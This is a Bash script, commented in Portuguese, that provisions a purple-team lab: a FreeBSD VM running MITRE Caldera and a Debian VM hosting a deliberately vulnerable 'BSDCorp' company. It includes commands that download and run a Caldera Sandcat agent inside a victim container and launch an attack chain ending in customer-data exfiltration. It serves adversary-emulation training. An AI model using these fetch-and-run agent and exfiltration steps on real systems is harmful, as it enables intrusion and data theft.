#!/usr/bin/env bash
# lab.sh — sobe os laboratórios da palestra "Purple Team - MITRE Caldera & BSD".
#
#   freebsd  VM FreeBSD 15.1 (red team): MITRE Caldera 5.3.0 via pkg, com as correções que a
#            pesquisa encontrou e a cadeia de ataque da BSDCorp já carregada.
#   bsdcorp  VM Debian 13 (empresa vítima): a BSDCorp em Docker (8 containers, 3 redes).
#
# As duas VMs nascem das imagens OFICIAIS (download.freebsd.org e cloud.debian.org), com
# checksum conferido, cloud-init e provisionamento por SSH. Nenhuma imagem pré-pronta e nenhum
# segredo versionado: chaves e senhas são geradas na sua máquina, em .lab/ (fora do git).
#
# Uso: ./lab.sh <comando>        (./lab.sh ajuda para a lista)
set -Eeuo pipefail

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# ----------------------------------------------------------------------------------------
# Configuração (todas sobrescrevíveis por variável de ambiente)
# ----------------------------------------------------------------------------------------
export LIBVIRT_DEFAULT_URI="${LIBVIRT_DEFAULT_URI:-qemu:///system}"
STATE_DIR="${LAB_STATE_DIR:-$REPO_DIR/.lab}"
CACHE_DIR="${LAB_CACHE_DIR:-${XDG_CACHE_HOME:-$HOME/.cache}/bsdlab}"
PREFIX="${LAB_PREFIX:-bsdlab}"
NET_NAME="${LAB_NET:-$PREFIX}"
SUBNET="${LAB_SUBNET:-192.168.77}"          # /24; o gateway (libvirt) fica no .1
POOL="${LAB_POOL:-default}"
ARSENAL="${LAB_ARSENAL:-basico}"            # basico | completo (hydra, john, metasploit...)

FBSD_VM="$PREFIX-freebsd"
FBSD_IP="$SUBNET.10"
FBSD_MAC="52:54:00:77:00:10"
FBSD_USER=redteam
FBSD_RAM="${LAB_FREEBSD_RAM:-4096}"
FBSD_CPUS="${LAB_FREEBSD_CPUS:-4}"
FBSD_DISK="${LAB_FREEBSD_DISK:-40}"         # GiB (o Caldera sozinho passa de 2 GiB de deps)
FBSD_RELEASE="${LAB_FREEBSD_RELEASE:-15.1-RELEASE}"
FBSD_IMG="FreeBSD-${FBSD_RELEASE}-amd64-BASIC-CLOUDINIT-zfs.qcow2"
FBSD_URL="https://download.freebsd.org/releases/VM-IMAGES/${FBSD_RELEASE}/amd64/Latest"

CORP_VM="$PREFIX-bsdcorp"
CORP_IP="$SUBNET.20"
CORP_MAC="52:54:00:77:00:20"
CORP_USER=sysadmin
CORP_RAM="${LAB_BSDCORP_RAM:-4096}"
CORP_CPUS="${LAB_BSDCORP_CPUS:-2}"
CORP_DISK="${LAB_BSDCORP_DISK:-30}"         # GiB
DEB_IMG="debian-13-genericcloud-amd64.qcow2"
DEB_URL="https://cloud.debian.org/images/cloud/trixie/latest"

# IDs fixos do conteúdo Caldera (labs/freeBSD-redteam/caldera)
ADV_ID="5f3d8a2e-6b1c-4e7a-9d20-b5dc0a7e2026"   # adversary "BSDCorp - cadeia completa v2"
SRC_ID="a41c7e90-2b6d-4f1e-8c35-d7e2b0c42026"   # fact source "bsdcorp"

SSH_KEY="$STATE_DIR/ssh/id_ed25519"
KNOWN_HOSTS="$STATE_DIR/ssh/known_hosts"
LOG_DIR="$STATE_DIR/logs"

# ----------------------------------------------------------------------------------------
# Utilitários
# ----------------------------------------------------------------------------------------
if [ -t 1 ]; then B=$'\e[1m'; G=$'\e[32m'; Y=$'\e[33m'; R=$'\e[31m'; N=$'\e[0m'
else B=; G=; Y=; R=; N=; fi
log()  { printf '%s==>%s %s\n' "$B" "$N" "$*"; }
ok()   { printf '    %s✓%s %s\n' "$G" "$N" "$*"; }
warn() { printf '    %s!%s %s\n' "$Y" "$N" "$*" >&2; }
die()  { printf '%sERRO:%s %s\n' "$R" "$N" "$*" >&2; exit 1; }
trap 'printf "%sfalhou na linha %s: %s%s\n" "$R" "$LINENO" "$BASH_COMMAND" "$N" >&2' ERR

vsh() { LC_ALL=C virsh "$@"; }   # saída do virsh em inglês (o parsing não pode depender do idioma)

need() { command -v "$1" >/dev/null 2>&1 || die "comando '$1' não encontrado ($2)"; }

SSH_OPTS=(-i "$SSH_KEY" -o IdentitiesOnly=yes -o StrictHostKeyChecking=accept-new
          -o UserKnownHostsFile="$KNOWN_HOSTS" -o ConnectTimeout=8
          -o ServerAliveInterval=15 -o LogLevel=ERROR)

vm_target() {
    case "$1" in
        freebsd) echo "$FBSD_USER@$FBSD_IP" ;;
        bsdcorp) echo "$CORP_USER@$CORP_IP" ;;
        *) die "VM desconhecida: $1 (use freebsd ou bsdcorp)" ;;
    esac
}
vm_ssh() { local who=$1; shift; ssh "${SSH_OPTS[@]}" -o BatchMode=yes "$(vm_target "$who")" "$@"; }

dom_state() { local s; s=$(vsh domstate "$1" 2>/dev/null) || true; echo "${s%%$'\n'*}"; }
net_active() { local s; s=$(vsh net-info "$NET_NAME" 2>/dev/null) && grep -q '^Active: *yes' <<<"$s"; }

caldera_env() {  # carrega CALDERA_* gerados no provisionamento
    [ -s "$STATE_DIR/freebsd.env" ] || die "credenciais do Caldera ausentes; rode ./lab.sh subir"
    # shellcheck disable=SC1091
    . "$STATE_DIR/freebsd.env"
    CALDERA_URL="http://$FBSD_IP:8888"
}
caldera_api() {  # método caminho [json]
    local args=(-fsS -m 30 -X "$1" -H "KEY: $CALDERA_API_KEY_RED" -H 'Content-Type: application/json')
    [ $# -ge 3 ] && args+=(--data "$3")
    curl "${args[@]}" "$CALDERA_URL/api/v2/$2"
}

# ----------------------------------------------------------------------------------------
# Pré-requisitos e estado local
# ----------------------------------------------------------------------------------------
check_host() {
    log "Conferindo o host"
    for c in virsh virt-install curl xz sha256sum sha512sum ssh ssh-keygen openssl tar python3; do
        need "$c" "instale o pacote correspondente"
    done
    if ! command -v xorriso >/dev/null && ! command -v genisoimage >/dev/null \
        && ! command -v mkisofs >/dev/null; then
        die "instale xorriso (ou genisoimage/mkisofs): é com ele que o ISO do cloud-init é gerado"
    fi
    [ -e /dev/kvm ] || die "/dev/kvm não existe: habilite a virtualização (VT-x/AMD-V) e o módulo kvm"
    vsh uri >/dev/null 2>&1 \
        || die "sem acesso ao libvirt em $LIBVIRT_DEFAULT_URI (seu usuário está no grupo libvirt?)"
    vsh pool-info "$POOL" >/dev/null 2>&1 \
        || die "storage pool '$POOL' não existe (crie com virt-manager ou defina LAB_POOL)"
    ok "libvirt: $(vsh uri), pool '$POOL'"
}

init_state() {
    mkdir -p "$STATE_DIR/ssh" "$LOG_DIR" "$STATE_DIR/cloud-init"
    chmod 700 "$STATE_DIR"
    if [ ! -f "$SSH_KEY" ]; then
        ssh-keygen -q -t ed25519 -N '' -C "bsdlab-$(date +%Y%m%d)" -f "$SSH_KEY"
        ok "chave SSH do lab gerada em $SSH_KEY"
    fi
    if [ ! -f "$STATE_DIR/console.env" ]; then
        # Senhas de console (virsh console), para quando o SSH não ajudar.
        ( umask 077
          { echo "FREEBSD_CONSOLE_PASSWORD=$(openssl rand -base64 18 | tr -d '/+=' | cut -c1-16)"
            echo "BSDCORP_CONSOLE_PASSWORD=$(openssl rand -base64 18 | tr -d '/+=' | cut -c1-16)"
          } > "$STATE_DIR/console.env" )
    fi
}

# ----------------------------------------------------------------------------------------
# Imagens oficiais (baixadas uma vez, conferidas pelo checksum publicado)
# ----------------------------------------------------------------------------------------
download() {  # url destino
    curl -fL --retry 3 --retry-delay 5 -C - -o "$2.part" "$1"
    mv "$2.part" "$2"
}

fetch_images() {
    log "Imagens oficiais (cache em $CACHE_DIR)"
    mkdir -p "$CACHE_DIR"

    if [ ! -s "$CACHE_DIR/$FBSD_IMG" ]; then
        local want
        want=$(curl -fsSL "$FBSD_URL/CHECKSUM.SHA256" | awk -v f="($FBSD_IMG.xz)" '$2 == f {print $4}')
        [ -n "$want" ] || die "não achei $FBSD_IMG.xz em $FBSD_URL/CHECKSUM.SHA256"
        download "$FBSD_URL/$FBSD_IMG.xz" "$CACHE_DIR/$FBSD_IMG.xz"
        echo "$want  $CACHE_DIR/$FBSD_IMG.xz" | sha256sum -c --quiet - \
            || die "SHA256 da imagem do FreeBSD não confere"
        xz -d -T0 "$CACHE_DIR/$FBSD_IMG.xz"
    fi
    ok "$FBSD_IMG"

    if [ ! -s "$CACHE_DIR/$DEB_IMG" ]; then
        local want
        want=$(curl -fsSL "$DEB_URL/SHA512SUMS" | awk -v f="$DEB_IMG" '$2 == f {print $1}')
        [ -n "$want" ] || die "não achei $DEB_IMG em $DEB_URL/SHA512SUMS"
        download "$DEB_URL/$DEB_IMG" "$CACHE_DIR/$DEB_IMG"
        echo "$want  $CACHE_DIR/$DEB_IMG" | sha512sum -c --quiet - \
            || { rm -f "$CACHE_DIR/$DEB_IMG"; die "SHA512 da imagem do Debian não confere"; }
    fi
    ok "$DEB_IMG"
}

# Envia a imagem para o pool do libvirt como volume-base (uma vez). As VMs usam um overlay
# qcow2 por cima dele (clone ligado): recriar uma VM do zero leva segundos e não duplica disco.
base_volume() {  # arquivo-local nome-do-volume
    local file=$1 vol=$2
    if ! vsh vol-info --pool "$POOL" "$vol" >/dev/null 2>&1; then
        vsh vol-create-as "$POOL" "$vol" "$(stat -c %s "$file")" --format raw >/dev/null
        vsh vol-upload --pool "$POOL" "$vol" "$file" >/dev/null
        vsh pool-refresh "$POOL" >/dev/null
    fi
    local path
    path=$(vsh vol-path --pool "$POOL" "$vol")
    path=${path//[$'\n\r ']/}       # o virsh imprime linhas em branco extras
    echo "$path"
}

# ----------------------------------------------------------------------------------------
# Rede e VMs
# ----------------------------------------------------------------------------------------
ensure_network() {
    log "Rede libvirt '$NET_NAME' ($SUBNET.0/24, NAT)"
    if ! vsh net-info "$NET_NAME" >/dev/null 2>&1; then
        if ip -4 route 2>/dev/null | grep -q "^$SUBNET\.0/"; then
            die "a faixa $SUBNET.0/24 já está em uso neste host; escolha outra com LAB_SUBNET=10.99.0"
        fi
        local xml="$STATE_DIR/net-$NET_NAME.xml"
        cat > "$xml" <<EOF
<network>
  <name>$NET_NAME</name>
  <forward mode='nat'/>
  <bridge name='virbr-${NET_NAME:0:9}' stp='on' delay='0'/>
  <domain name='$NET_NAME.test' localOnly='yes'/>
  <ip address='$SUBNET.1' netmask='255.255.255.0'>
    <dhcp>
      <range start='$SUBNET.100' end='$SUBNET.200'/>
      <host mac='$FBSD_MAC' name='freebsd-redteam' ip='$FBSD_IP'/>
      <host mac='$CORP_MAC' name='bsdcorp' ip='$CORP_IP'/>
    </dhcp>
  </ip>
</network>
EOF
        vsh net-define "$xml" >/dev/null
        vsh net-autostart "$NET_NAME" >/dev/null
    fi
    net_active || vsh net-start "$NET_NAME" >/dev/null
    ok "ativa"
}

pick_osinfo() {  # candidatos em ordem de preferência
    local list c
    list=$(virt-install --osinfo list 2>/dev/null | tr ',' '\n' | sed 's/^ *//')
    for c in "$@"; do
        if grep -qx "$c" <<<"$list"; then echo "$c"; return; fi
    done
    echo generic
}

crypt_pw() { openssl passwd -6 -stdin <<<"$1"; }

# ISO "cidata" (NoCloud) gerado aqui e anexado como CD-ROM comum. Não usamos o --cloud-init do
# virt-install de propósito: ele cria a VM numa "fase de instalação" com on_reboot=destroy, e
# as duas imagens reiniciam no primeiro boot (o FreeBSD 15.1 atualiza o sistema base via
# pkgbase e reinicia), o que deixava a VM desligada no meio do caminho.
seed_volume() {  # nome-da-vm dir-cloud-init
    local vol="$1-seed.iso" iso="$2/seed.iso"
    rm -f "$iso"
    if command -v xorriso >/dev/null; then
        xorriso -as mkisofs -quiet -o "$iso" -V cidata -J -r "$2/user-data" "$2/meta-data" 2>/dev/null
    elif command -v genisoimage >/dev/null; then
        genisoimage -quiet -o "$iso" -V cidata -J -r "$2/user-data" "$2/meta-data"
    else
        mkisofs -quiet -o "$iso" -V cidata -J -r "$2/user-data" "$2/meta-data"
    fi
    vsh vol-delete --pool "$POOL" "$vol" >/dev/null 2>&1 || true
    vsh vol-create-as "$POOL" "$vol" "$(stat -c %s "$iso")" --format raw >/dev/null
    vsh vol-upload --pool "$POOL" "$vol" "$iso" >/dev/null
}

write_cloudinit_freebsd() {
    local dir="$STATE_DIR/cloud-init/freebsd" pw
    mkdir -p "$dir"
    pw=$(sed -n 's/^FREEBSD_CONSOLE_PASSWORD=//p' "$STATE_DIR/console.env")
    cat > "$dir/meta-data" <<EOF
instance-id: $FBSD_VM
local-hostname: freebsd-redteam
EOF
    # nuageinit(7) do FreeBSD: "packages" roda antes de "users" (o sudo já existe quando a
    # regra do sudoers é escrita) e "runcmd" só roda no fim do boot: o arquivo .done marca
    # que o primeiro boot terminou. Sem "default" em users, o usuário freebsd/freebsd não é criado.
    cat > "$dir/user-data" <<EOF
#cloud-config
hostname: freebsd-redteam
timezone: America/Sao_Paulo
ssh_pwauth: false
package_update: true
packages:
  - sudo
users:
  - name: $FBSD_USER
    gecos: Red Team (lab)
    groups: wheel
    shell: /bin/sh
    passwd: '$(crypt_pw "$pw")'
    sudo: 'ALL=(ALL) NOPASSWD: ALL'
    ssh_authorized_keys:
      - $(cat "$SSH_KEY.pub")
runcmd:
  - sysrc sshd_enable=YES
  - service sshd status || service sshd start
  - touch /var/db/bsdlab-firstboot.done
EOF
}

write_cloudinit_bsdcorp() {
    local dir="$STATE_DIR/cloud-init/bsdcorp" pw
    mkdir -p "$dir"
    pw=$(sed -n 's/^BSDCORP_CONSOLE_PASSWORD=//p' "$STATE_DIR/console.env")
    cat > "$dir/meta-data" <<EOF
instance-id: $CORP_VM
local-hostname: bsdcorp
EOF
    cat > "$dir/user-data" <<EOF
#cloud-config
hostname: bsdcorp
fqdn: bsdcorp.$NET_NAME.test
timezone: America/Sao_Paulo
ssh_pwauth: false
users:
  - name: $CORP_USER
    gecos: Sysadmin BSDCorp
    groups: [sudo]
    shell: /bin/bash
    lock_passwd: false
    passwd: '$(crypt_pw "$pw")'
    sudo: 'ALL=(ALL) NOPASSWD:ALL'
    ssh_authorized_keys:
      - $(cat "$SSH_KEY.pub")
package_update: true
packages:
  - ca-certificates
  - curl
  - python3
EOF
}

create_vm() {  # nome mac ram cpus disco-GiB volume-base osinfo dir-cloud-init
    local name=$1 mac=$2 ram=$3 cpus=$4 disk=$5 base=$6 os=$7 ci=$8
    if vsh dominfo "$name" >/dev/null 2>&1; then
        ok "$name já existe"
        [ "$(dom_state "$name")" = running ] || vsh start "$name" >/dev/null
        return
    fi
    local ip
    [ "$name" = "$FBSD_VM" ] && ip=$FBSD_IP || ip=$CORP_IP
    [ -f "$KNOWN_HOSTS" ] && ssh-keygen -R "$ip" -f "$KNOWN_HOSTS" >/dev/null 2>&1 || true
    vsh vol-info --pool "$POOL" "$name.qcow2" >/dev/null 2>&1 \
        || vsh vol-create-as "$POOL" "$name.qcow2" "${disk}G" --format qcow2 \
               --backing-vol "$base" --backing-vol-format qcow2 >/dev/null
    seed_volume "$name" "$ci"
    virt-install --name "$name" --memory "$ram" --vcpus "$cpus" --cpu host-passthrough \
        --osinfo "$os" --import \
        --disk "vol=$POOL/$name.qcow2,bus=virtio" \
        --disk "vol=$POOL/$name-seed.iso,device=cdrom" \
        --network "network=$NET_NAME,model=virtio,mac=$mac" \
        --rng /dev/urandom --graphics vnc,listen=127.0.0.1 --noautoconsole >/dev/null
    # Com --graphics none (sem dispositivo de vídeo) o kernel cloud do Debian 13 reseta logo
    # depois do GRUB, em loop. VNC só em 127.0.0.1; o console serial continua: virsh console.
    ok "$name criada ($ram MiB, $cpus vCPU, ${disk} GiB, osinfo $os)"
}

wait_ready() {  # vm descrição comando-de-prontidão timeout-s
    local who=$1 what=$2 probe=$3 limit=$4 t=0
    printf '    aguardando %s' "$what"
    until vm_ssh "$who" "$probe" >/dev/null 2>&1; do
        t=$((t + 10))
        if [ "$t" -ge "$limit" ]; then
            echo
            die "$what não ficou pronta em ${limit}s; veja o console: virsh -c $LIBVIRT_DEFAULT_URI console $( [ "$who" = freebsd ] && echo "$FBSD_VM" || echo "$CORP_VM")"
        fi
        printf '.'
        sleep 10
    done
    echo
    ok "$what pronta"
}

push_dir() {  # vm diretório-local destino-remoto
    tar -C "$2" --exclude=./docs --exclude=./artex --exclude=__pycache__ -cf - . \
        | vm_ssh "$1" "rm -rf '$3' && mkdir -p '$3' && tar -C '$3' -xf -"
}

provision_bsdcorp() {
    push_dir bsdcorp "$REPO_DIR/labs/BSDCorps-empresa-vitima" /tmp/bsdlab-bsdcorp
    vm_ssh bsdcorp "sudo bash /tmp/bsdlab-bsdcorp/provision.sh $CORP_IP"
    vm_ssh bsdcorp "sudo cat /root/bsdlab-credenciais.txt" > "$STATE_DIR/bsdcorp.env"
}

provision_freebsd() {
    push_dir freebsd "$REPO_DIR/labs/freeBSD-redteam" /tmp/bsdlab-freebsd
    vm_ssh freebsd "sudo env LAB_ARSENAL=$ARSENAL sh /tmp/bsdlab-freebsd/provision.sh $FBSD_IP"
    vm_ssh freebsd "sudo cat /root/bsdlab-credenciais.txt" > "$STATE_DIR/freebsd.env"
}

# ----------------------------------------------------------------------------------------
# Comandos
# ----------------------------------------------------------------------------------------
cmd_subir() {
    check_host
    init_state
    fetch_images

    log "Volumes-base no pool '$POOL'"
    local fbase cbase
    fbase=$(base_volume "$CACHE_DIR/$FBSD_IMG" "$PREFIX-base-freebsd-${FBSD_RELEASE%-RELEASE}.qcow2")
    cbase=$(base_volume "$CACHE_DIR/$DEB_IMG" "$PREFIX-base-debian13.qcow2")
    ok "$fbase"
    ok "$cbase"

    ensure_network

    log "Máquinas virtuais"
    write_cloudinit_freebsd
    write_cloudinit_bsdcorp
    create_vm "$FBSD_VM" "$FBSD_MAC" "$FBSD_RAM" "$FBSD_CPUS" "$FBSD_DISK" "$fbase" \
        "$(pick_osinfo freebsd15.1 freebsd15.0 freebsd14.3 freebsd14.2 freebsd14.0)" \
        "$STATE_DIR/cloud-init/freebsd"
    create_vm "$CORP_VM" "$CORP_MAC" "$CORP_RAM" "$CORP_CPUS" "$CORP_DISK" "$cbase" \
        "$(pick_osinfo debian13 debian12)" "$STATE_DIR/cloud-init/bsdcorp"

    log "Primeiro boot (cloud-init)"
    wait_ready bsdcorp "BSDCorp ($CORP_IP)" \
        'cloud-init status --wait >/dev/null 2>&1; sudo -n true' 1200
    wait_ready freebsd "FreeBSD ($FBSD_IP)" \
        'test -f /var/db/bsdlab-firstboot.done && test ! -e /firstboot && sudo -n true' 1800

    log "Provisionando as duas VMs em paralelo (10 a 25 min; logs em $LOG_DIR)"
    : > "$LOG_DIR/bsdcorp.log"; : > "$LOG_DIR/freebsd.log"
    ( provision_bsdcorp ) >"$LOG_DIR/bsdcorp.log" 2>&1 & local pc=$!
    ( provision_freebsd ) >"$LOG_DIR/freebsd.log" 2>&1 & local pf=$!
    local lc="" lf="" c f
    while kill -0 "$pc" 2>/dev/null || kill -0 "$pf" 2>/dev/null; do
        c=$(grep '^==>' "$LOG_DIR/bsdcorp.log" | tail -n1 || true)
        f=$(grep '^==>' "$LOG_DIR/freebsd.log" | tail -n1 || true)
        [ "$c" != "$lc" ] && [ -n "$c" ] && printf '    [bsdcorp] %s\n' "${c#==> }" && lc=$c
        [ "$f" != "$lf" ] && [ -n "$f" ] && printf '    [freebsd] %s\n' "${f#==> }" && lf=$f
        sleep 5
    done
    local rc=0 rf=0
    wait "$pc" || rc=$?
    wait "$pf" || rf=$?
    if [ "$rc" -ne 0 ]; then
        tail -n 25 "$LOG_DIR/bsdcorp.log" >&2
        die "provisionamento da BSDCorp falhou (log completo: $LOG_DIR/bsdcorp.log)"
    fi
    if [ "$rf" -ne 0 ]; then
        tail -n 25 "$LOG_DIR/freebsd.log" >&2
        die "provisionamento do FreeBSD falhou (log completo: $LOG_DIR/freebsd.log)"
    fi
    ok "as duas VMs estão provisionadas"
    cmd_credenciais
    cat <<EOF

${B}Próximos passos${N}
  1. Abra o Caldera:   http://$FBSD_IP:8888   (usuário red, senha acima)
  2. Acesso inicial:   ./lab.sh agente      planta o Sandcat no pivô (teampass-web)
                       ou faça você mesmo pelo RCE do TeamPass (labs/BSDCorps-empresa-vitima/docs/caso-de-uso.md)
  3. Cadeia completa:  ./lab.sh operacao    ou, na UI: Operations > adversary "BSDCorp - cadeia completa v2",
                       fact source "bsdcorp", planner atomic, grupo red
  Desligar: ./lab.sh parar   |   apagar tudo: ./lab.sh destruir
EOF
}

cmd_status() {
    local vm ip
    for vm in "$FBSD_VM:$FBSD_IP" "$CORP_VM:$CORP_IP"; do
        ip=${vm#*:}; vm=${vm%%:*}
        printf '%-18s %-10s %s\n' "$vm" "$(dom_state "$vm" | sed 's/^$/ausente/')" "$ip"
    done
    printf '\n'
    local name url code
    for name in "Caldera|http://$FBSD_IP:8888/" "TeamPass|http://$CORP_IP:8081/index.php" \
                "VAmPI|http://$CORP_IP:5000/"; do
        url=${name#*|}; name=${name%%|*}
        code=$(curl -s -o /dev/null -m 4 -w '%{http_code}' "$url" || true)
        case "$code" in 200|302) printf '%-9s %s %s\n' "$name" "${G}no ar${N}" "$url" ;;
                        *) printf '%-9s %s %s\n' "$name" "${R}fora (HTTP ${code:-000})${N}" "$url" ;; esac
    done
}

cmd_credenciais() {
    log "Credenciais (geradas nesta máquina; arquivos em $STATE_DIR, fora do git)"
    local f
    for f in freebsd.env bsdcorp.env console.env; do
        [ -s "$STATE_DIR/$f" ] && { echo "  # $f"; grep -v '^#' "$STATE_DIR/$f" | sed 's/^/  /'; }
    done
    echo "  # SSH: ./lab.sh ssh freebsd   |   ./lab.sh ssh bsdcorp"
    echo "  # Credenciais do CENÁRIO (o que o atacante descobre): labs/BSDCorps-empresa-vitima/README.md"
}

agent_json() {  # paw do agente Sandcat VIVO no pivô (grupo red, usuário nginx, beacon recente)
    python3 -c '
import json, sys
from datetime import datetime, timezone
agora = datetime.now(timezone.utc)
def vivo(a):
    try:
        visto = datetime.strptime(a.get("last_seen", ""), "%Y-%m-%dT%H:%M:%SZ")
    except ValueError:
        return False
    limite = max(int(a.get("sleep_max") or 60), 30) * 2
    return (agora - visto.replace(tzinfo=timezone.utc)).total_seconds() <= limite
ags = [a for a in json.load(sys.stdin) if a.get("group") == "red"
       and a.get("username") == "nginx" and a.get("trusted") and vivo(a)]
ags.sort(key=lambda a: a["last_seen"], reverse=True)
print(ags[0]["paw"] if ags else "")'
}

cmd_agente() {
    caldera_env
    log "Acesso inicial simulado: Sandcat dentro do pivô (teampass-web), como o usuário nginx"
    echo "    (equivale ao pós-RCE da GHSA-988j; para fazer o ataque de verdade, veja docs/caso-de-uso.md)"
    local paw
    paw=$(caldera_api GET agents | agent_json)
    if [ -n "$paw" ]; then ok "já existe um agente vivo no pivô: $paw"; return; fi
    # Nome novo a cada deploy: sobrescrever um sandcat em execução dá ETXTBSY ("Text file
    # busy"), pegadinha registrada em docs/config_caldera_troubleshooting.md, seção 8.2.
    local bin
    bin="/tmp/.sc-$(date +%s)"
    vm_ssh bsdcorp "sudo docker exec -u nginx teampass-web sh -c 'curl -sf -X POST -H file:sandcat.go -H platform:linux $CALDERA_URL/file/download -o $bin && chmod +x $bin'" \
        || die "o pivô não conseguiu baixar o Sandcat de $CALDERA_URL (o Caldera está no ar? ./lab.sh status)"
    vm_ssh bsdcorp "sudo docker exec -d -u nginx teampass-web $bin -server $CALDERA_URL -group red"
    for _ in $(seq 1 30); do
        paw=$(caldera_api GET agents | agent_json)
        [ -n "$paw" ] && break
        sleep 3
    done
    [ -n "$paw" ] || die "o agente não registrou em 90s"
    # Beacon mais curto que o padrão (30-60s) para a demo não arrastar.
    caldera_api PATCH "agents/$paw" '{"sleep_min": 3, "sleep_max": 6}' >/dev/null
    ok "agente $paw registrado no Caldera (grupo red, beacon 3-6s)"
}

cmd_operacao() {
    caldera_env
    local paw planner op
    paw=$(caldera_api GET agents | agent_json)
    [ -n "$paw" ] || die "nenhum agente vivo no pivô; rode antes: ./lab.sh agente"
    planner=$(caldera_api GET planners | python3 -c '
import json, sys
print(next((p["id"] for p in json.load(sys.stdin) if p.get("name") == "atomic"), ""))')
    [ -n "$planner" ] || die "planner atomic não encontrado no Caldera"
    log "Operação: adversary 'BSDCorp - cadeia completa v2', planner atomic, agente $paw"
    op=$(caldera_api POST operations "$(python3 -c '
import json, sys, time
print(json.dumps({"name": "BSDCorp - cadeia completa v2 (lab.sh " + time.strftime("%Y-%m-%d %H:%M") + ")",
  "adversary": {"adversary_id": sys.argv[1]}, "source": {"id": sys.argv[2]},
  "planner": {"id": sys.argv[3]}, "group": "red", "autonomous": 1, "auto_close": True,
  "state": "running", "obfuscator": "plain-text", "jitter": "2/4"}))' "$ADV_ID" "$SRC_ID" "$planner")" \
        | python3 -c 'import json,sys; print(json.load(sys.stdin)["id"])')
    ok "operação $op criada; acompanhe também em http://$FBSD_IP:8888 (Operations)"
    local state n=0
    while :; do
        state=$(caldera_api GET "operations/$op" | python3 -c 'import json,sys; print(json.load(sys.stdin)["state"])')
        [ "$state" = finished ] && break
        n=$((n + 1)); [ "$n" -le 180 ] || die "a operação não terminou em 15 min (estado: $state)"
        printf '\r    estado: %-10s links concluídos: %s ' "$state" \
            "$(caldera_api GET "operations/$op/links" | python3 -c 'import json,sys; print(sum(1 for l in json.load(sys.stdin) if l.get("finish")))')"
        sleep 5
    done
    echo
    log "Resultado"
    caldera_api GET "operations/$op/links" > "$STATE_DIR/ultima-operacao-links.json"
    local fails
    fails=$(python3 - "$STATE_DIR/ultima-operacao-links.json" <<'EOF'
import json, sys
links = json.load(open(sys.argv[1]))
links.sort(key=lambda l: l.get("decide", ""))
nomes = {0: "sucesso", 1: "erro", 124: "timeout", -2: "descartado", -3: "na fila"}
falhas = 0
for i, l in enumerate(links, 1):
    st = l.get("status")
    falhas += st != 0
    print(f"    {i}. {nomes.get(st, st):<9} {l['ability']['name']}", file=sys.stderr)
print(falhas)
EOF
)
    local exfil
    exfil=$(python3 -c '
import json, sys
links = json.load(open(sys.argv[1]))
print(next((l["id"] for l in links if "Exfil" in l["ability"]["name"]), ""))' "$STATE_DIR/ultima-operacao-links.json")
    if [ -n "$exfil" ]; then
        log "Saída do último degrau (exfiltração da tabela clientes)"
        caldera_api GET "operations/$op/links/$exfil/result" | python3 -c '
import base64, json, sys
r = base64.b64decode(json.load(sys.stdin).get("result") or b"").decode("utf-8", "replace")
try:
    r = json.loads(r).get("stdout", r)
except ValueError:
    pass
print("    " + r.strip().replace("\n", "\n    "))'
    fi
    [ "$fails" = 0 ] || die "$fails degrau(s) não terminaram com sucesso; veja a operação na UI do Caldera"
    ok "cadeia completa: todos os degraus com sucesso"
}

cmd_ssh() {
    [ $# -ge 1 ] || die "uso: ./lab.sh ssh <freebsd|bsdcorp> [comando]"
    local who=$1; shift
    exec ssh "${SSH_OPTS[@]}" "$(vm_target "$who")" "$@"
}

cmd_parar() {
    local vm
    for vm in "$CORP_VM" "$FBSD_VM"; do
        [ "$(dom_state "$vm")" = running ] || continue
        vsh shutdown "$vm" >/dev/null
        for _ in $(seq 1 30); do [ "$(dom_state "$vm")" = running ] || break; sleep 3; done
        [ "$(dom_state "$vm")" = running ] && { warn "$vm não desligou; forçando"; vsh destroy "$vm" >/dev/null; }
        ok "$vm desligada"
    done
}

cmd_iniciar() {
    net_active || vsh net-start "$NET_NAME" >/dev/null
    local vm
    for vm in "$FBSD_VM" "$CORP_VM"; do
        [ "$(dom_state "$vm")" = running ] || vsh start "$vm" >/dev/null
        ok "$vm ligada"
    done
    echo "    os serviços sobem sozinhos (rc.d no FreeBSD, restart: unless-stopped no Docker)."
    echo "    o agente Sandcat não sobrevive a reboot do pivô: rode ./lab.sh agente de novo."
}

cmd_destruir() {
    local tudo=0 sim=0 a
    for a in "$@"; do
        case "$a" in --tudo) tudo=1 ;; -y|--sim) sim=1 ;; *) die "opção desconhecida: $a" ;; esac
    done
    echo "Isto apaga as VMs $FBSD_VM e $CORP_VM, os discos delas e a rede $NET_NAME."
    [ "$tudo" = 1 ] && echo "Com --tudo: também os volumes-base, o cache de imagens ($CACHE_DIR) e $STATE_DIR."
    if [ "$sim" != 1 ]; then
        read -r -p "Confirma? [s/N] " a
        [[ $a =~ ^[sSyY]$ ]] || { echo "nada feito"; return; }
    fi
    local vm
    for vm in "$FBSD_VM" "$CORP_VM"; do
        if vsh dominfo "$vm" >/dev/null 2>&1; then
            [ "$(dom_state "$vm")" = running ] && vsh destroy "$vm" >/dev/null
            vsh undefine "$vm" >/dev/null
        fi
        vsh vol-delete --pool "$POOL" "$vm.qcow2" >/dev/null 2>&1 || true
        vsh vol-delete --pool "$POOL" "$vm-seed.iso" >/dev/null 2>&1 || true
        ok "$vm removida"
    done
    if vsh net-info "$NET_NAME" >/dev/null 2>&1; then
        vsh net-destroy "$NET_NAME" >/dev/null 2>&1 || true
        vsh net-undefine "$NET_NAME" >/dev/null
        ok "rede $NET_NAME removida"
    fi
    [ -f "$KNOWN_HOSTS" ] && { ssh-keygen -R "$FBSD_IP" -f "$KNOWN_HOSTS" >/dev/null 2>&1 || true;
                               ssh-keygen -R "$CORP_IP" -f "$KNOWN_HOSTS" >/dev/null 2>&1 || true; }
    rm -f "$STATE_DIR"/freebsd.env "$STATE_DIR"/bsdcorp.env
    if [ "$tudo" = 1 ]; then
        vsh vol-list --pool "$POOL" | awk -v p="$PREFIX-base-" 'index($1, p) == 1 {print $1}' \
            | while read -r v; do vsh vol-delete --pool "$POOL" "$v" >/dev/null && ok "volume $v removido"; done
        rm -rf "$CACHE_DIR" "$STATE_DIR"
        ok "cache e estado local removidos"
    fi
}

cmd_ajuda() {
    cat <<EOF
Uso: ./lab.sh <comando>

  subir              cria e provisiona as duas VMs (pode rodar de novo; retoma do ponto em que parou)
  status             estado das VMs e dos serviços
  credenciais        senhas e chaves geradas nesta instalação
  agente             planta o agente Sandcat no pivô (simula o acesso inicial)
  operacao           roda a cadeia "BSDCorp - cadeia completa v2" pela API e mostra o resultado
